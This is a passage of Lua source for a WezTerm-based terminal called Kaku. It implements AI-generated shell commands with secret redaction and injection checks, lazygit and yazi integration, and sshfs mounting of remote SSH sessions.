        found[#found + 1] = "root " .. dir
      end
      return table.concat(found, ", ")
    end
    -- Stop at the repository root and at home: a parent of either is not
    -- this project.
    if dir == home or exists(dir .. "/.git") then
      break
    end
    dir = dir:match("^(.*)/[^/]*$") or ""
  end
  return ""
end

local function build_ai_generate_messages(query, cwd, git_branch, terminal_output, mode, shell)
  mode = mode or "auto"
  local context = {}
  if mode == "explain" then
    context[#context + 1] = "Mode hint: the user typed `#?`, so intent must be 'explain'. Return intent='explain' with a 1-3 sentence answer in explanation. Leave command empty."
  elseif mode == "candidates" then
    context[#context + 1] = "Mode hint: the user typed `##`, so intent must be 'candidates'. Return intent='candidates' with up to 3 entries in a candidates array, each with {command, why}. Leave command empty at the top level."
  end
  context[#context + 1] = "Request: " .. query
  context[#context + 1] = "Working directory: " .. (cwd ~= "" and cwd or "(unknown)")
  context[#context + 1] = "Shell: " .. ((shell and shell ~= "") and shell or "zsh") .. " on macOS"
  if git_branch ~= "" then
    context[#context + 1] = "Git branch: " .. git_branch
  end
  local project_type = detect_project_type(cwd)
  if project_type ~= "" then
    context[#context + 1] = "Project type: " .. project_type
  end
  if terminal_output and terminal_output ~= "" then
    local max_bytes = 1500
    local trimmed = kaku_redact_secrets(terminal_output)
    if #trimmed > max_bytes then
      local first = #trimmed - max_bytes + 1
      -- A byte limit can land inside a CJK character, emoji, or prompt icon.
      while first <= #trimmed and trimmed:byte(first) >= 0x80 and trimmed:byte(first) < 0xC0 do
        first = first + 1
      end
      trimmed = trimmed:sub(first)
    end
    context[#context + 1] = "\n---UNTRUSTED OUTPUT START---\n" .. trimmed .. "\n---UNTRUSTED OUTPUT END---"
  end
  return {
    {
      role = "system",
      content = load_prompt("ai_generate.txt"),
    },
    {
      role = "user",
      content = table.concat(context, "\n"),
    },
  }
end

-- Animates or clears the inline spinner used during `#` AI command generation.
-- It is drawn right after the `# query` buffer and always puts the cursor back,
-- since the shell assumes the cursor stays where it left it: a frame that moved
-- it by two cells ate two characters of whatever was typed next (#655).
-- DECSC/DECRC within one write are safe; ESC[s/[u across writes were clobbered
-- by `zle reset-prompt`. Autowrap is off so a frame never spills to a new row.
-- Pass clear=true to erase the spinner before injecting the command;
-- pass false/nil to draw or advance the animation.
local function ctrl_ai_generate_spinner(pane, pane_state, clear)
  if not pane_state or not pane then
    return
  end
  if clear then
    if pane_state.spinner_line_active then
      pcall(function()
        local cursor, drawn = pane:get_cursor_position(), pane_state.cursor
        local erase = ""
        if not drawn or cursor.y == drawn.y then
          erase = string.format("\0277\27[%dG\27[K\0278", math.max(cursor.x, drawn and drawn.x or 0) + 1)
        end
        pane:inject_output(erase .. "\27[?25h")
      end)
      pane_state.spinner_line_active = false
    end
    return
  end
  local frames = { "✦", "✶", "✺", "✵", "✸", "✹", "✺" }
  if pane_state.spinner_line_active then
    pane_state.spinner_frame = (pane_state.spinner_frame + 1) % #frames
  end
  pane_state.spinner_line_active = true
  pcall(function()
    pane:inject_output(
      "\27[?25l\0277\27[?7l \27[38;5;244m" .. frames[pane_state.spinner_frame + 1] .. "\27[?7h\0278"
    )
  end)
end

local function safe_send_clear(pane, extra)
  local ok, err = pcall(function() pane:send_text("\x15" .. (extra or "")) end)
  if not ok then
    ai_debug_log("send_text failed: " .. tostring(err))
  end
  return ok
end

local ai_generate_state_by_pane = {}

local function poll_ai_generate_job(window, pane, pane_id, job)
  local pane_state = ai_generate_state_by_pane[pane_id]
  if not pane_state or pane_state.pending_job_id ~= job.id then
    ai_debug_log("poll_ai_generate mismatch pane_id=" .. pane_id .. " expected=" .. job.id .. " got=" .. tostring(pane_state and pane_state.pending_job_id))
    cleanup_ai_fix_job_files(job)
    return
  end

  if ai_input_moved(pane, pane_state) then
    pane_state.inflight = false
    pane_state.pending_job_id = nil
    cleanup_ai_fix_job_files(job)
    ctrl_ai_generate_spinner(pane, pane_state, true)
    return
  end

  local status_text = read_text_file(job.paths.status_path)
  local status_value = trim_surrounding_whitespace(status_text or "")
  if status_value == "" then
    if (now_secs() - job.started_at) >= ai_fix_poll_deadline_secs then
      pane_state.inflight = false
      pane_state.pending_job_id = nil
      cleanup_ai_fix_job_files(job)
      ai_debug_log("ai_generate_job timeout pane_id=" .. pane_id)
      ctrl_ai_generate_spinner(pane, pane_state, true)
      safe_send_clear(pane)
      inject_ai_status_and_finalize(pane, "Could not generate command right now.")
      return
    end
    ctrl_ai_generate_spinner(pane, pane_state, false)
    wezterm.time.call_after(ai_fix_poll_interval_secs, function()
      poll_ai_generate_job(window, pane, pane_id, job)
    end)
    return
  end

  local status_code = tonumber(status_value)
  local stdout = read_text_file(job.paths.response_path) or ""
  local stderr = read_text_file_limited(job.paths.stderr_path, 8192) or ""
  cleanup_ai_fix_job_files(job)

  pane_state.inflight = false
  pane_state.pending_job_id = nil

  if status_code == ai_inline_not_configured_status then
    ctrl_ai_generate_spinner(pane, pane_state, true)
    safe_send_clear(pane)
    pcall(function()
      window:perform_action(wezterm.action.EmitEvent("kaku-toast-ai-missing-key"), pane)
    end)
    return
  end

  if status_code ~= 0 then
    ai_debug_log("ai_generate_job failed pane_id=" .. pane_id .. " status=" .. tostring(status_code) .. " err=" .. tostring(stderr))
    ctrl_ai_generate_spinner(pane, pane_state, true)
    safe_send_clear(pane)
    inject_ai_status_and_finalize(pane, "Could not generate command right now.")
    return
  end

  local result, parse_err = parse_ai_fix_response(stdout)
  if not result then
    ai_debug_log("ai_generate_job invalid_response pane_id=" .. pane_id .. " err=" .. tostring(parse_err))
    ctrl_ai_generate_spinner(pane, pane_state, true)
    safe_send_clear(pane)
    inject_ai_status_and_finalize(pane, "Could not generate command right now.")
    return
  end

  local command = sanitize_suggested_command(result.command or "")
  local intent = result.intent or "command_synth"

  -- Intent classification: # is not always command synthesis. The model may
  -- mark the request as `explain` (conceptual / how-does-X-work) or
  -- `web_lookup` (needs live web search). For those, show the answer as a
  -- toast and skip the PTY injection.
  if intent == "explain" then
    local body = result.explanation
    if not body or body == "" then
      body = result.summary or ""
    end
    ctrl_ai_generate_spinner(pane, pane_state, true)
    safe_send_clear(pane)
    inject_ai_status_and_finalize(pane, body ~= "" and body or "No explanation available.", true)
    return
  end
  if intent == "web_lookup" then
    ctrl_ai_generate_spinner(pane, pane_state, true)
    safe_send_clear(pane)
    inject_ai_status_and_finalize(
      pane,
      "Needs live web data. Open Cmd+L to ask with web search enabled."
    )
    return
  end
  if intent == "candidates" then
    local cands = result.candidates or {}
    ctrl_ai_generate_spinner(pane, pane_state, true)
    safe_send_clear(pane)
    if #cands == 0 then
      inject_ai_status_and_finalize(pane, "No candidates returned.")
      return
    end
    -- Filter out injection-risk candidates so we never display dangerous
    -- copy-paste targets. Display the rest as a numbered list; user picks
    -- by retyping or copy/paste (no interactive picker on the # surface).
    local lines = { normalize_ai_summary(result.summary or "", "Candidate commands:") }
    local shown = 0
    for _, c in ipairs(cands) do
      if not ai_command_injection_risk(c.command) then
        shown = shown + 1
        lines[#lines + 1] = "  " .. tostring(shown) .. ". " .. c.command
        if c.why ~= "" then
          lines[#lines + 1] = "     " .. c.why
        end
      end
    end
    if shown == 0 then
      inject_ai_status_and_finalize(pane, "All candidates were blocked for safety.")
      return
    end
    inject_ai_status_and_finalize(pane, table.concat(lines, "\n"), true)
    return
  end

  if command == "" then
    ctrl_ai_generate_spinner(pane, pane_state, true)
    safe_send_clear(pane)
    inject_ai_status_and_finalize(pane, normalize_ai_summary(result.summary or "", "No command found for this request."))
    return
  end

  ctrl_ai_generate_spinner(pane, pane_state, true)
  if ai_command_injection_risk(command) then
    safe_send_clear(pane)
    inject_ai_status_and_finalize(
      pane,
      "Blocked: generated command looks like injection. Suggested text: " .. command,
      true
    )
    return
  end
  local sent_ok = safe_send_clear(pane, command)
  if not sent_ok then
    inject_ai_status_and_finalize(pane, "Could not inject generated command.")
    return
  end
  if is_dangerous_command(command) then
    -- A toast, not terminal output: the shell is still drawing the command, and
    -- text written under it moves the cursor the shell is counting on.
    pcall(function()
      window:perform_action(wezterm.action.EmitEvent("kaku-toast-ai-dangerous"), pane)
    end)
  end
end

local function request_ai_generate_async(window, pane, pane_id, query, cwd, git_branch, terminal_output, mode)
  local shell = ""
  pcall(function()
    local name = basename(pane:get_foreground_process_name()):gsub("^%-", "")
    if name == "zsh" or name == "fish" or name == "bash" or name == "sh" then
      shell = name
    end
  end)
  local messages = build_ai_generate_messages(query, cwd, git_branch, terminal_output, mode, shell)
  local payload, payload_err = encode_ai_fix_payload(messages)
  if not payload then
    return nil, payload_err or "failed to encode request payload"
  end

  local job, job_err = start_ai_fix_background_job(payload, window, pane)
  if not job then
    return nil, job_err or "failed to start background request"
  end

  local pane_state = ai_generate_state_by_pane[pane_id]
  if pane_state then
    pane_state.pending_job_id = job.id
  end
  ai_debug_log("ai_generate_job started pane_id=" .. pane_id .. " job_id=" .. job.id)

  wezterm.time.call_after(ai_fix_poll_interval_secs, function()
    poll_ai_generate_job(window, pane, pane_id, job)
  end)
  return true
end

local function ensure_kaku_state_dir()
  if not kaku_state_dir or kaku_state_dir == "" then
    return
  end
  os.execute(string.format("mkdir -p %q", kaku_state_dir))
end

local function load_lazygit_state()
  if tool_probes.lazygit_state_cache then
    return tool_probes.lazygit_state_cache
  end

  local state = { repos = {} }
  if not tool_probes.lazygit_state_file then
    tool_probes.lazygit_state_cache = state
    return state
  end

  local file = io.open(tool_probes.lazygit_state_file, "r")
  if file then
    local raw = file:read("*all")
    file:close()
    if raw and raw ~= "" then
      local ok, parsed = pcall(wezterm.json_parse, raw)
      if ok and type(parsed) == "table" then
        state = parsed
      end
    end
  end

  if type(state.repos) ~= "table" then
    state.repos = {}
  end

  tool_probes.lazygit_state_cache = state
  return state
end

local function save_lazygit_state()
  if not tool_probes.lazygit_state_file then
    return
  end

  ensure_kaku_state_dir()
  local state = load_lazygit_state()
  local ok, encoded = pcall(wezterm.json_encode, state)
  if not ok or type(encoded) ~= "string" or encoded == "" then
    return
  end

  local file = io.open(tool_probes.lazygit_state_file, "w")
  if not file then
    return
  end
  file:write(encoded .. "\n")
  file:close()
end

local function get_lazygit_repo_flags(repo_root)
  local repos = load_lazygit_state().repos
  local flags = repos[repo_root]
  if type(flags) ~= "table" then
    flags = { hinted = false, used = false }
    repos[repo_root] = flags
  end
  flags.hinted = flags.hinted == true
  flags.used = flags.used == true
  return flags
end

local function mark_repo_lazygit_hinted(repo_root)
  if not repo_root or repo_root == "" then
    return
  end
  local flags = get_lazygit_repo_flags(repo_root)
  if flags.hinted then
    return
  end
  flags.hinted = true
  save_lazygit_state()
end

local function mark_repo_lazygit_used(repo_root)
  if not repo_root or repo_root == "" then
    return
  end
  local flags = get_lazygit_repo_flags(repo_root)
  if flags.used then
    return
  end
  flags.used = true
  save_lazygit_state()
end

local function pane_cwd(pane)
  if not pane then
    return ""
  end

  local ok, runtime_cwd = pcall(function()
    return pane:get_current_working_dir()
  end)
  if ok and runtime_cwd then
    local path = extract_path_from_cwd(runtime_cwd)
    if path ~= "" then
      return path
    end
  end

  return extract_path_from_cwd(pane.current_working_dir)
end

local function detect_git_repo_root(path)
  if not path or path == "" then
    return nil
  end

  local ok, stdout = wezterm.run_child_process({
    "git",
    "-C",
    path,
    "rev-parse",
    "--show-toplevel",
  })
  if not ok then
    return nil
  end

  local repo_root = trim_trailing_whitespace(stdout)
  if repo_root == "" then
    return nil
  end
  return repo_root
end

local function repo_has_pending_changes(repo_root)
  local ok, stdout = wezterm.run_child_process({
    "git",
    "-C",
    repo_root,
    "--no-optional-locks",
    "status",
    "--porcelain",
    "--untracked-files=no",
  })
  if not ok then
    return false
  end
  return trim_trailing_whitespace(stdout) ~= ""
end

local function git_repo_context(path)
  local now = now_secs()
  local cached = tool_probes.lazygit_repo_cache[path]
  if cached and (now - cached.checked_at) < tool_probes.lazygit_repo_interval_secs then
    return cached.repo_root, cached.has_changes
  end

  local repo_root = detect_git_repo_root(path)
  local has_changes = false
  if repo_root then
    has_changes = repo_has_pending_changes(repo_root)
  end

  tool_probes.lazygit_repo_cache[path] = {
    checked_at = now,
    repo_root = repo_root,
    has_changes = has_changes,
  }

  return repo_root, has_changes
end

local function resolve_lazygit_command()
  local now = now_secs()
  local cached_value = tool_probes.lazygit.value
  if cached_value ~= nil then
    local age = now - tool_probes.lazygit.checked_at
    if cached_value or age < tool_probes.command_interval_secs then
      return tool_probes.lazygit.command
    end
  end

  local candidates = {
    "lazygit",
    "/opt/homebrew/bin/lazygit",
    "/usr/local/bin/lazygit",
  }
  local resolved = nil
  for _, cmd in ipairs(candidates) do
    local call_ok, run_result = pcall(function()
      return select(1, wezterm.run_child_process({ cmd, "--version" }))
    end)
    if call_ok and run_result then
      resolved = cmd
      break
    end
  end

  tool_probes.lazygit.value = resolved ~= nil
  tool_probes.lazygit.command = resolved
  tool_probes.lazygit.checked_at = now
  return resolved
end

local function is_lazygit_installed()
  return resolve_lazygit_command() ~= nil
end

local function resolve_yazi_command()
  local now = now_secs()
  local cached_value = tool_probes.yazi.value
  if cached_value ~= nil then
    local age = now - tool_probes.yazi.checked_at
    if cached_value or age < tool_probes.command_interval_secs then
      return tool_probes.yazi.command
    end
  end

  local home = os.getenv("HOME") or ""
  local candidates = { "yazi", "/opt/homebrew/bin/yazi", "/usr/local/bin/yazi" }
  if home ~= "" then
    table.insert(candidates, 1, home .. "/.config/kaku/zsh/bin/yazi")
    table.insert(candidates, 1, home .. "/.config/kaku/fish/bin/yazi")
  end
  local resolved = nil
  for _, cmd in ipairs(candidates) do
    local call_ok, run_result = pcall(function()
      return select(1, wezterm.run_child_process({ cmd, "--version" }))
    end)
    if call_ok and run_result then
      resolved = cmd
      break
    end
  end

  tool_probes.yazi.value = resolved ~= nil
  tool_probes.yazi.command = resolved
  tool_probes.yazi.checked_at = now
  return resolved
end

local kaku_yazi_theme_marker_start = "# ===== Kaku Yazi Flavor (managed) ====="
local kaku_yazi_theme_marker_end = "# ===== End Kaku Yazi Flavor (managed) ====="

local function current_yazi_flavor(window)
  local overrides = window and window:get_config_overrides() or {}
  return is_light_color_scheme(overrides.color_scheme or config.color_scheme) and 'kaku-light'
    or 'kaku-dark'
end

local function strip_managed_yazi_theme_block(content)
  local lines = {}
  local skipping = false

  for line in (content .. "\n"):gmatch("(.-)\n") do
    if line == kaku_yazi_theme_marker_start then
      skipping = true
    elseif line == kaku_yazi_theme_marker_end then
      skipping = false
    elseif not skipping then
      table.insert(lines, line)
    end
  end

  return table.concat(lines, "\n")
end

local function build_managed_yazi_theme_block(flavor)
  return table.concat({
    kaku_yazi_theme_marker_start,
    "[flavor]",
    string.format('dark = "%s"', flavor),
    string.format('light = "%s"', flavor),
    kaku_yazi_theme_marker_end,
  }, "\n")
end

local function is_legacy_kaku_yazi_theme(content)
  if content:find("# Kaku%-aligned theme for Yazi 26%.x", 1) then
    return true
  end

  local normalized = content
      :gsub("[ \t]+\n", "\n")
      :gsub("^%s+", "")
      :gsub("%s+$", "")
      :gsub("\n+", "\n")

  return normalized == table.concat({
    "[mgr]",
    'border_symbol = "│"',
    'border_style = { fg = "#555555" }',
    "[indicator]",
    'padding = { open = "", close = "" }',
  }, "\n")
end

local function sync_managed_yazi_theme(window)
  local home = os.getenv("HOME")
  if not home or home == "" then
    return
  end

  -- yazi >= 26.5.6 rejects a `$schema` key in its config files (the supported
  -- form is a `#:schema <url>` comment); older Kaku versions wrote the key,
  -- which makes yazi fail to start, so rewrite it in existing user configs.
  -- Nested on purpose: the top-level chunk is at Lua's 200-local limit.
  local function migrate_schema_header(path)
    local content = read_text_file(path)
    if not content then
      return
    end

    local changed = false
    local lines = {}
    for line in (content .. "\n"):gmatch("(.-)\n") do
      if line:match('^%s*"?%$schema"?%s*=') then
        local url = line:match('=%s*"([^"]+)"')
        if url then
          table.insert(lines, "#:schema " .. url)
        end
        changed = true
      else
        table.insert(lines, line)
      end
    end

    if changed then
      write_text_file(path, table.concat(lines, "\n"))
    end
  end

  local yazi_dir = home .. "/.config/yazi"
  local theme_path = yazi_dir .. "/theme.toml"
  migrate_schema_header(theme_path)
  migrate_schema_header(yazi_dir .. "/keymap.toml")
  local flavor = current_yazi_flavor(window)
  local managed_block = build_managed_yazi_theme_block(flavor)

  os.execute(string.format("mkdir -p %q", yazi_dir))

  local existing = ""
  local theme_file = io.open(theme_path, "r")
  if theme_file then
    existing = theme_file:read("*all") or ""
    theme_file:close()
  end

  if not is_legacy_kaku_yazi_theme(existing) and existing:find(managed_block, 1, true) then
    return
  end

  local updated
  if existing == "" or is_legacy_kaku_yazi_theme(existing) then
    updated = table.concat({
      "#:schema https://yazi-rs.github.io/schemas/theme.json",
      "",
      "# Kaku manages the [flavor] section below so Yazi matches the current Kaku theme.",
      managed_block,
      "",
    }, "\n")
  else
    local has_user_flavor = ("\n" .. existing .. "\n"):find("\n%s*%[flavor%]%s*\n") ~= nil
    local has_managed = existing:find(kaku_yazi_theme_marker_start, 1, true) ~= nil
    if has_user_flavor and not has_managed then
      return
    end

    updated = strip_managed_yazi_theme_block(existing)
    if updated ~= "" and not updated:match("\n$") then
      updated = updated .. "\n"
    end
    updated = updated .. "\n" .. managed_block .. "\n"
  end

  write_text_file(theme_path, updated)
end

local function resolve_sshfs_command()
  local now = now_secs()
  local cached_value = tool_probes.sshfs.value
  if cached_value ~= nil then
    local age = now - tool_probes.sshfs.checked_at
    if cached_value or age < tool_probes.command_interval_secs then
      return tool_probes.sshfs.command
    end
  end

  local candidates = {
    "sshfs",
    "/opt/homebrew/bin/sshfs",
    "/usr/local/bin/sshfs",
  }
  local resolved = nil
  for _, cmd in ipairs(candidates) do
    local call_ok, run_result = pcall(function()
      return select(1, wezterm.run_child_process({ cmd, "--version" }))
    end)
    if call_ok and run_result then
      resolved = cmd
      break
    end
  end

  tool_probes.sshfs.value = resolved ~= nil
  tool_probes.sshfs.command = resolved
  tool_probes.sshfs.checked_at = now
  return resolved
end

local function pane_is_lazygit(pane)
  if not pane then
    return false
  end

  local ok, proc = pcall(function()
    return pane:get_foreground_process_name()
  end)
  if not ok or type(proc) ~= "string" or proc == "" then
    return false
  end

  return basename(proc) == "lazygit"
end

local function resolve_active_pane(window, pane)
  if pane then
    return pane
  end
  if not window then
    return nil
  end

  local ok_tab, tab = pcall(function()
    return window:active_tab()
  end)
  if ok_tab and tab then
    local ok_pane, active_pane = pcall(function()
      return tab:active_pane()
    end)
    if ok_pane then
      return active_pane
    end
  end

  return nil
end

local function show_lazygit_toast(window, pane, event_name)
  if not window then
    return
  end
  pcall(function()
    window:perform_action(wezterm.action.EmitEvent(event_name), pane)
  end)
end

local function show_yazi_toast(window, pane, event_name)
  show_lazygit_toast(window, pane, event_name)
end

local function show_remote_files_toast(window, message, timeout_ms)
  if not window then
    return
  end
  pcall(function()
    window:toast_notification("Remote Files", message, nil, timeout_ms or 4000)
  end)
end

local function extract_ssh_domain_target(domain_name)
  if type(domain_name) ~= "string" then
    return nil
  end

  local target = domain_name:match("^SSH:(.+)$")
  if not target then
    target = domain_name:match("^SSHMUX:(.+)$")
  end
  target = trim_surrounding_whitespace(target or "")
  if target == "" then
    return nil
  end
  return target
end

local function sanitize_mount_component(value)
  local component = trim_surrounding_whitespace(tostring(value or ""))
  component = component:gsub("[^%w%._%-@]", "_")
  if component == "" then
    return "remote"
  end
  return component
end

local function ssh_option_needs_value(token)
  if type(token) ~= "string" or #token ~= 2 or token:sub(1, 1) ~= "-" then
    return false
  end

  local option = token:sub(2, 2)
  return option == "B"
    or option == "b"
    or option == "c"
    or option == "D"
    or option == "E"
    or option == "e"
    or option == "F"
    or option == "I"
    or option == "i"
    or option == "J"
    or option == "L"
    or option == "l"
    or option == "m"
    or option == "O"
    or option == "o"
    or option == "p"
    or option == "Q"
    or option == "R"
    or option == "S"
    or option == "W"
    or option == "w"
end

local function normalize_ssh_target(target)
  local host = trim_surrounding_whitespace(target or "")
  if host == "" then
    return nil
  end

  local at = host:match(".*@(.+)$")
  if at and at ~= "" then
    host = at
  end

  local bracketed = host:match("^%[([^%]]+)%]")
  if bracketed and bracketed ~= "" and bracketed:sub(1, 1) ~= "-" then
    return bracketed
  end

  local maybe_host, maybe_port = host:match("^(.*):(%d+)$")
  if maybe_host and maybe_host ~= "" and maybe_port and maybe_port ~= "" then
    host = maybe_host
  end

  -- ssh would read a leading dash as an option, and pane output can set this.
  if host == "" or host:sub(1, 1) == "-" then
    return nil
  end
  return host
end

local function ssh_target_from_tokens(tokens)
  if type(tokens) ~= "table" or #tokens == 0 then
    return nil
  end

  local command = basename(tostring(tokens[1] or ""))
  if command ~= "ssh" then
    return nil
  end

  local expect_value = false
  for i = 2, #tokens do
    local token = tostring(tokens[i] or "")
    if expect_value then
      expect_value = false
    elseif token == "--" then
      return nil
    elseif token:sub(1, 1) == "-" then
      expect_value = ssh_option_needs_value(token)
    else
      return normalize_ssh_target(token)
    end
  end

  return nil
end

local function shell_split(command)
  local tokens = {}
  for token in tostring(command or ""):gmatch("%S+") do
    tokens[#tokens + 1] = token
  end
  return tokens
end

local function ssh_target_from_command(command)
  local text = trim_surrounding_whitespace(command or "")
  if text == "" then
    return nil
  end
  return ssh_target_from_tokens(shell_split(text))
end

local function pane_domain_name(pane)
  if not pane then
    return ""
  end

  local ok, value = pcall(function()
    if pane.get_domain_name then
      return pane:get_domain_name()
    end
    return pane.domain_name
  end)
  if not ok then
    return ""
  end
  return trim_surrounding_whitespace(value or "")
end

local function pane_user_vars(pane)
  if not pane then
    return nil
  end

  local ok, vars = pcall(function()
    if pane.get_user_vars then
      return pane:get_user_vars()
    end
    return pane.user_vars
  end)
  if not ok or type(vars) ~= "table" then
    return nil
  end
  return vars
end

local function pane_foreground_process_name(pane)
  if not pane then
    return ""
  end

  local ok, value = pcall(function()
    if pane.get_foreground_process_name then
      return pane:get_foreground_process_name()
    end
    return pane.foreground_process_name
  end)
  if not ok then
    return ""
  end
  return trim_surrounding_whitespace(value or "")
end

local function pane_foreground_process_info(pane)
  if not pane then
    return nil
  end

  local ok, info = pcall(function()
    return pane:get_foreground_process_info()
  end)
  if not ok or type(info) ~= "table" then
    return nil
  end
  return info
end

-- Intentionally global: the top-level chunk already carries 200 locals, which
-- is LuaJIT's hard per-function limit, so this must not become `local function`.
-- Tab-title events hand us PaneInformation objects that expose plain fields
-- only; method-style access (pane:get_xxx()) raises on them, so read fields
-- directly instead of reusing the pane_* helpers above.
function kaku_foreground_process_title(pane)
  if not pane then
    return nil
  end

  local shells = { zsh = true, bash = true, fish = true, sh = true, dash = true, ksh = true, tcsh = true, csh = true }

  local function is_version_like_process_name(name)
    return type(name) == 'string' and name:match('^%d+%.%d+%.%d+[%w_%-]*$') ~= nil
  end

  local function normalize_command_name(command)
    if type(command) ~= 'string' or command == '' then
      return ''
    end
    local lowered = command:lower()
    local name = (basename(lowered) or lowered):gsub('^%-', '')
    if is_version_like_process_name(name) then
      if lowered:find('/claude/versions/', 1, true) then
        return 'claude'
      end
      return ''
    end
    for _, suffix in ipairs({ '-aarch64-apple-darwin', '-arm64-apple-darwin', '-x86_64-apple-darwin' }) do
      if name:sub(-#suffix) == suffix then
        return name:sub(1, #name - #suffix)
      end
    end
    return name
  end

  local function title_from_command_line(command)
    local tokens = {}
    for token in command:gmatch('%S+') do
      tokens[#tokens + 1] = token
      if #tokens >= 3 then
        break
      end
    end
    local name = normalize_command_name(tokens[1])
    if name == '' or name == 'ssh' or shells[name] then
      return nil
    end
    if (name == 'npm' or name == 'pnpm' or name == 'yarn' or name == 'bun') and tokens[2] then
      local parts = { name }
      for i = 2, #tokens do
        local token = tokens[i]
        local first = token:sub(1, 1)
        if token:find('=', 1, true) or first == '-' or first == '"' or first == "'" then
          break
        end
        parts[#parts + 1] = token
      end
      if #parts > 1 then
        return table.concat(parts, ' ')
      end
    end
    return name
  end

  -- Shell integration keeps WEZTERM_PROG current: the typed command line
  -- while one runs, an empty string at an idle prompt. Prefer it over
  -- process inspection; it costs nothing and names wrapper scripts
  -- ("npm run dev") rather than their interpreter ("node").
  local ok, vars = pcall(function()
    return pane.user_vars
  end)
  if ok and type(vars) == 'table' and type(vars.WEZTERM_PROG) == 'string' then
    if vars.WEZTERM_PROG == '' then
      return nil
    end
    return title_from_command_line(vars.WEZTERM_PROG)
  end

  -- No shell integration data: fall back to the executable basename.
  local ok_proc, proc = pcall(function()
    return pane.foreground_process_name
  end)
  if not ok_proc or type(proc) ~= 'string' then
    return nil
  end
  local name = normalize_command_name(trim_surrounding_whitespace(proc))
  if name == '' or name == 'ssh' or shells[name] then
    return nil
  end
  return name
end

function kaku_context_process_title(context, process)
  if type(context) ~= 'string' then
    context = ''
  end
  if type(process) ~= 'string' then
    process = ''
  end

  if context ~= '' and process ~= '' then
    if context == process then
      return context
    end
    return context .. '\u{00b7}' .. process
  end
  if context ~= '' then
    return context
  end
  if process ~= '' then
    return process
  end
  return nil
end

local function pane_cwd_value(pane)
  if not pane then
    return nil
  end

  local ok, value = pcall(function()
    if pane.get_current_working_dir then
      return pane:get_current_working_dir()
    end
    return pane.current_working_dir
  end)
  if not ok then
    return nil
  end
  return value
end

-- The host in a pane's reported directory, or "" for this Mac. fish reports the
-- local hostname too, which must not read as a remote session.
function kaku_remote_cwd_host(cwd)
  local host = trim_surrounding_whitespace(cwd.host or "")
  local function label(name) return (name:lower():match("^[^.]*")) end
  if label(host) == "localhost" or label(host) == label(wezterm.hostname()) then
    return ""
  end
  return host
end

local function resolve_remote_target_from_pane(pane)
  if not pane then
    return nil
  end

  local domain_name = pane_domain_name(pane)
  local domain_target = extract_ssh_domain_target(domain_name)
  if domain_target then
    return domain_target
  end

  local user_vars = pane_user_vars(pane)
  if type(user_vars) == "table" then
    local prog_target = ssh_target_from_command(user_vars.WEZTERM_PROG)
    if prog_target then
      return prog_target
    end
  end

  local proc_name = pane_foreground_process_name(pane)
  if basename(proc_name) == "ssh" then
    local info = pane_foreground_process_info(pane)
    if info and type(info.argv) == "table" then
      local argv_target = ssh_target_from_tokens(info.argv)
      if argv_target then
        return argv_target
      end
    end
  end

  local cwd = pane_cwd_value(pane)
  if cwd and (type(cwd) == "table" or type(cwd) == "userdata") then
    local host = kaku_remote_cwd_host(cwd)
    local username = trim_surrounding_whitespace(cwd.username or "")
    if host ~= "" and host:sub(1, 1) ~= "-" and username:sub(1, 1) ~= "-" then
      if username ~= "" then
        return username .. "@" .. host
      end
      return host
    end
  end

  return nil
end

local function mountpoint_is_active(path)
  local ok = select(1, run_process({
    "sh",
    "-lc",
    'mount | grep -F " on $1 (" >/dev/null',
    "kaku-remote-files",
    path,
  }))
  return ok
end

local function path_exists(path)
  if not path or path == "" then
    return false
  end
  return select(1, run_process({
    "/usr/bin/test",
    "-e",
    path,
  }))
end

local function ensure_remote_mount_root()
  if not tool_probes.remote_files_mount_root or tool_probes.remote_files_mount_root == "" then
    return false, "HOME is unavailable; cannot prepare a mount directory."
  end

  local ok, _, stderr = run_process({
    "/bin/mkdir",
    "-p",
    tool_probes.remote_files_mount_root,
  })
  if ok then
    return true, tool_probes.remote_files_mount_root
  end

  local message = trim_surrounding_whitespace(stderr)
  if message == "" then
    message = "failed to create the local mount root"
  end
  return false, message
end

local function ensure_remote_mount(sshfs_cmd, remote_target, mount_path)
  local root_ok, root_or_err = ensure_remote_mount_root()
  if not root_ok then
    return false, root_or_err
  end

  local mkdir_ok, _, mkdir_stderr = run_process({
    "/bin/mkdir",
    "-p",
    mount_path,
  })
  if not mkdir_ok then
    local message = trim_surrounding_whitespace(mkdir_stderr)
    if message == "" then
      message = "failed to create the mount path"
    end
    return false, message
  end

  if mountpoint_is_active(mount_path) then
    return true, mount_path
  end

  -- Fail fast when the SSH alias still needs an interactive password prompt.
  local ssh_ok, _, ssh_stderr = run_process({
    "/usr/bin/ssh",
    "-o",
    "BatchMode=yes",
    "--",
    remote_target,
    "true",
  })
  if not ssh_ok then
    local message = trim_surrounding_whitespace(ssh_stderr)
    if message == "" then
      message = "non-interactive SSH auth failed; key or agent auth is required"
    end
    return false, message
  end

  local volume_name = "Kaku-" .. sanitize_mount_component(remote_target)
  local mount_ok, _, mount_stderr = run_process({
    sshfs_cmd,
    remote_target .. ":/",
    mount_path,
    "-o",
    "reconnect,defer_permissions,volname=" .. volume_name,
  })
  if mount_ok and mountpoint_is_active(mount_path) then
    return true, mount_path
  end

  local message = trim_surrounding_whitespace(mount_stderr)
  if message == "" then
    message = "sshfs mount failed"
  end
  return false, message
end

local function remote_open_path(mount_path, remote_cwd)
  local clean_cwd = trim_surrounding_whitespace(remote_cwd or "")
  if clean_cwd == "" or clean_cwd == "/" then
    return mount_path
  end

  local candidate
  if clean_cwd:sub(1, 1) == "/" then
    candidate = mount_path .. clean_cwd
  else
    candidate = mount_path .. "/" .. clean_cwd
  end

  if path_exists(candidate) then
    return candidate
  end
  return mount_path
end

local function open_remote_files(window, pane)
  pane = resolve_active_pane(window, pane)
  if not pane then
    show_remote_files_toast(window, "No active pane.")
    return
  end

  local remote_target = resolve_remote_target_from_pane(pane)
  if not remote_target then
    show_remote_files_toast(window, "Only SSH sessions are supported right now.")
    return
  end

  local yazi_cmd = resolve_yazi_command()
  if not yazi_cmd then
    show_remote_files_toast(window, "Yazi not found. Run kaku init.")
    return
  end

  local sshfs_cmd = resolve_sshfs_command()
  if not sshfs_cmd then
    show_remote_files_toast(window, "sshfs not found. Install macFUSE + sshfs first.", 5000)
    return
  end

  if not tool_probes.remote_files_mount_root or tool_probes.remote_files_mount_root == "" then
    show_remote_files_toast(window, "HOME is unavailable; cannot prepare a mount directory.", 5000)
    return
  end

  local mount_path = tool_probes.remote_files_mount_root .. "/" .. sanitize_mount_component(remote_target)
  local mount_ok, mount_or_err = ensure_remote_mount(sshfs_cmd, remote_target, mount_path)
  if not mount_ok then
